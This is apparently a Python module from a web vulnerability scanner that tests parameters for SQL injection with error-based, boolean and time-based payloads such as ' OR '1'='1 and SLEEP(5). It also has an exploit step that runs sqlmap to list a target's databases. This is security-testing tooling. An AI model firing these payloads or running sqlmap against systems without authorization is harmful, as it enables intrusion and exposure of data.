"""SQL injection: error-based, boolean-diff, time-based. Non-destructive only."""

from __future__ import annotations

import re

from ....context import Context
from ....findings import Finding
from ..base import Baseline, Check, CheckBudget, Target, build_url, timed_get

_DESTRUCTIVE = re.compile(r"\b(drop|delete|insert\s+into|update\s+.*\bset\b|truncate|--\s*$|;--)", re.I)


class SQLiCheck(Check):
    id = "web-sqli"
    name = "SQL injection"
    category = "sqli"
    owasp = "A03:2021"
    cwe = 89
    source_skill = "exploiting-api-injection-vulnerabilities"
    payload_categories = ("sqli",)
    parts = ("query", "body")

    _SLEEP = [("' AND SLEEP(5)-- -", 5), ("'||pg_sleep(5)-- -", 5),
              ("' AND 1=1 WAITFOR DELAY '0:0:5'-- -", 5), ("1) AND SLEEP(5)-- -", 5)]

    def _errors(self, ctx: Context):
        pats = []
        for s in ctx.data.signatures("db_errors"):
            try:
                pats.append((s.get("dbms", "?"), re.compile(s["pattern"], re.I)))
            except re.error:
                pass
        return pats

    def probe(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        base = Baseline().get(ctx, target, budget)
        if base is None:
            return []
        errs = self._errors(ctx)

        # 1. error-based: single quote
        r, _ = timed_get(ctx, build_url(target, (target.example or "1") + "'"), budget)
        if r is not None:
            for dbms, rx in errs:
                if rx.search(r.text) and not rx.search(base["sample"]):
                    return [self.finding(
                        target, name=f"SQL injection — {dbms} error triggered", severity="high",
                        confidence="firm", payload="'",
                        evidence={"dbms": dbms, "error_snippet": _snip(r.text, rx)},
                        remediation="Use parameterised queries / prepared statements.",
                    )]

        # 2. boolean diff:  ' OR '1'='1  vs  ' AND '1'='2
        rt, _ = timed_get(ctx, build_url(target, (target.example or "1") + "' OR '1'='1"), budget)
        rf, _ = timed_get(ctx, build_url(target, (target.example or "1") + "' AND '1'='2"), budget)
        if rt is not None and rf is not None:
            dt = abs(len(rt.content) - base["length"])
            df = abs(len(rf.content) - base["length"])
            if rt.status_code == base["status"] and df > 60 and dt < 30 and len(rt.content) != len(rf.content):
                return [self.finding(
                    target, name="SQL injection — boolean-based (response differs)", severity="high",
                    confidence="tentative", payload="' OR '1'='1  /  ' AND '1'='2",
                    evidence={"true_len": len(rt.content), "false_len": len(rf.content),
                              "baseline_len": base["length"]},
                    remediation="Use parameterised queries / prepared statements.",
                )]

        # 3. time-based (one confirm retry)
        for payload, delay in self._SLEEP:
            if budget.exhausted:
                break
            r1, t1 = timed_get(ctx, build_url(target, (target.example or "1") + payload), budget)
            if r1 is None or t1 < delay - 1 or t1 > delay + 8:
                continue
            r2, t2 = timed_get(ctx, build_url(target, (target.example or "1") + payload), budget)
            if r2 is not None and t2 >= delay - 1:
                return [self.finding(
                    target, name="SQL injection — time-based blind", severity="high",
                    confidence="firm", payload=payload,
                    evidence={"timing": {"baseline_s": round(base["time"], 2),
                                         "test_s": round(t1, 2), "confirm_s": round(t2, 2)}},
                    remediation="Use parameterised queries / prepared statements.",
                )]
        return []


    def exploit(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        """--sqlmap-dump: hand the URL to sqlmap for enumeration (bounded)."""
        import shutil
        import subprocess
        import tempfile
        if not shutil.which("sqlmap"):
            return []
        url = build_url(target, target.example or "1")
        outdir = tempfile.mkdtemp(prefix="orz-sqlmap-")
        cmd = ["sqlmap", "-u", url, "-p", target.param, "--batch", "--level", "2", "--risk", "1",
               "--technique", "BEUST", "--dbs", "--threads", "2", "--flush-session",
               "--output-dir", outdir, "--answers=crack=N", "--disable-coloring"]
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=900)
        except (subprocess.SubprocessError, OSError) as e:
            return [self.finding(target, name="sqlmap run failed", severity="info",
                                 confidence="tentative", evidence={"error": str(e)})]
        text = out.stdout
        if "is vulnerable" in text or "available databases" in text:
            dbs = []
            for line in text.splitlines():
                line = line.strip()
                if line.startswith("[*] ") and len(line) < 80:
                    dbs.append(line[4:])
            return [self.finding(
                target, name="SQL injection confirmed & exploited by sqlmap", severity="critical",
                confidence="confirmed", payload=f"sqlmap -u {url} -p {target.param} --dbs",
                evidence={"databases": dbs[:20], "sqlmap_output_dir": outdir},
                remediation="Use parameterised queries / prepared statements.",
            )]
        return []


def _snip(text: str, rx: re.Pattern) -> str:
    m = rx.search(text)
    if not m:
        return ""
    s = max(0, m.start() - 30)
    return text[s:m.end() + 30].replace("\n", " ")
